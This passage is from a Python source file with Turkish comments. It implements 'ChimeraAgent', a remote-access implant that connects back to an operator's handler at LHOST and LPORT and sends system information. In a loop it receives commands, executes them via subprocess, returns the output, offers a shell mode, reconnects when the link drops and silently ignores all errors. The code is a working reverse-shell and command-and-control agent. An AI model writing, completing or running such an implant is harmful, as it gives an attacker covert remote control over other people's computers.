                result = (
                    stdout.decode("cp1254")
                    if sys.platform == "win32"
                    else stdout.decode("utf-8")
                )
            except:
                result = stdout.decode("utf-8", errors="ignore")

            if not result.strip():
                if proc.returncode == 0:
                    result = "[+] Komut başarıyla çalıştırıldı (Çıktı yok)."
                else:
                    result = f"[!] Komut hatayla bitti - çıkış kodu: {proc.returncode}"

            return result
        except subprocess.TimeoutExpired:
            proc.kill()
            return "[!] Komut zaman aşımına uğradı (30s)"
        except Exception as e:
            return f"[!] Komut Çalıştırma Hatası: {e!s}"

    # --------------------------------------------------------
    # Ana Döngü
    # --------------------------------------------------------
    def run(self):
        """Ajanın ana çalışma döngüsü.

        1. Handler'a bağlan
        2. Sistem bilgisini gönder
        3. Komut al → çalıştır → sonuç gönder döngüsü
        4. Bağlantı koparsa yeniden bağlan
        """
        # İlk bağlantı
        if not self.connect() and not self.reconnect():
            return

        # Sistem bilgisini gönder
        self.send_sysinfo()

        # Ana komut döngüsü
        while self.running:
            try:
                # Komut bekle
                cmd = self.recv_data()
                if not cmd:
                    # Bağlantı kopmuş, yeniden bağlan
                    if not self.reconnect():
                        break
                    continue

                # Komutu çalıştır
                output = self.execute_command(cmd)

                # Shell modu kendi iletişimini yönetir, sentinel dönerse gönderme
                if output == "__SHELL_COMPLETED__":
                    continue

                # Sonucu gönder
                self.send_data(output)

            except Exception:
                # Herhangi bir hata durumunda yeniden bağlan
                if self.running and not self.reconnect():
                    break

        # Temiz çıkış
        self.close_socket()


# ============================================================
# Ana Giriş Noktası
# ============================================================
if __name__ == "__main__":
    try:
        agent = ChimeraAgent(LHOST, LPORT)
        agent.run()
    except Exception:
        pass
